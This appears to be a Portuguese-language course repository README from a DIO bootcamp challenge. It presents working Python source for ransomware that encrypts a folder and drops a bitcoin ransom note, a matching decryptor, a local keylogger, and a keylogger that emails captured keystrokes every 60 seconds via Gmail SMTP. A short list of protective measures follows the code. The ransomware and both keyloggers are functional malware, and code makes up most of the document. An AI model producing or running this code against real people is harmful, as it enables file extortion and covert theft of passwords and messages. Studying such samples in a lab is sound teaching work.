# Desafio DIO — Simulação de Ransomware e Keylogger em Python

Este repositório reúne os códigos desenvolvidos durante o desafio da DIO sobre **simulação de malwares simples em Python e medidas de proteção**, realizados exclusivamente em ambiente controlado para fins educacionais.

> **Aviso:** Todo o conteúdo deste projeto tem finalidade exclusivamente educativa. Os testes foram executados apenas em pastas e arquivos de teste locais (`test_files`).

---

## 1. Ransomware e Descriptografia (`ransoware.py` e `descriptografar.py`)

Simulação do funcionamento básico de um ransomware usando criptografia simétrica com a biblioteca `cryptography` (`Fernet`):

- **Criptografia (`ransoware.py`):** gera e salva a chave em `chave.key`, percorre os arquivos de teste na pasta `test_files` usando `os.walk`, criptografa o conteúdo e cria o arquivo de aviso `LEIA ISSO.txt`.
- **Descriptografia (`descriptografar.py`):** carrega a chave de `chave.key`, localiza os arquivos em `test_files` (ignorando os scripts e arquivos `.key`) e restaura o conteúdo original com `f.decrypt(dados)`.

### Código (`ransoware.py`)
```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

### Código (`descriptografar.py`)
```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```

### Como executar
```bash
pip install cryptography
python ransoware.py
python descriptografar.py
```

---

## 2. Keylogger (`keylogger.py` e `keylogger_email.py`)

Simulação de captura de teclas utilizando a biblioteca `pynput`:

- **Captura local (`keylogger.py`):** utiliza `keyboard.Listener` para escutar as teclas pressionadas, trata teclas especiais (`space`, `enter`, `tab`, `backspace`, `esc`), ignora teclas de controle (`shift`, `ctrl`, `alt`, `caps_lock`, `cmd`) e grava o resultado em `log.txt` com codificação `utf-8`.
- **Envio automático por e-mail (`keylogger_email.py`):** acumula os caracteres capturados em memória e utiliza `smtplib`, `email.mime.text.MIMEText` e `threading.Timer` para enviar os logs a cada 60 segundos via SMTP.

### Código (`keylogger.py`)
```python
from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

### Código (`keylogger_email.py`)
```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "seu_email@gmail.com"
EMAIL_DESTINO = "seu_email@gmail.com"
SENHA_EMAIL = "sua_senha_de_app"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

    log = ""

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass  # Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
```

### Como executar
```bash
pip install pynput
python keylogger.py
```

---

## 3. Como se proteger

Durante o desafio, também foram abordadas boas práticas de defesa contra esse tipo de ameaça:

- **Backups regulares:** manter cópias de segurança offline ou em nuvem com versionamento reduz o impacto de ataques de ransomware.
- **Princípio do menor privilégio:** evitar rodar aplicações desconhecidas com permissões de administrador.
- **Antivírus / EDR e firewall:** monitoram comportamentos suspeitos, como criptografia em massa de arquivos ou conexões SMTP inesperadas.
- **Autenticação em duas etapas e Senhas de App:** protegem contas de e-mail contra uso indevido de credenciais.
- **Conscientização:** desconfiar de anexos, links e scripts de origem desconhecida.
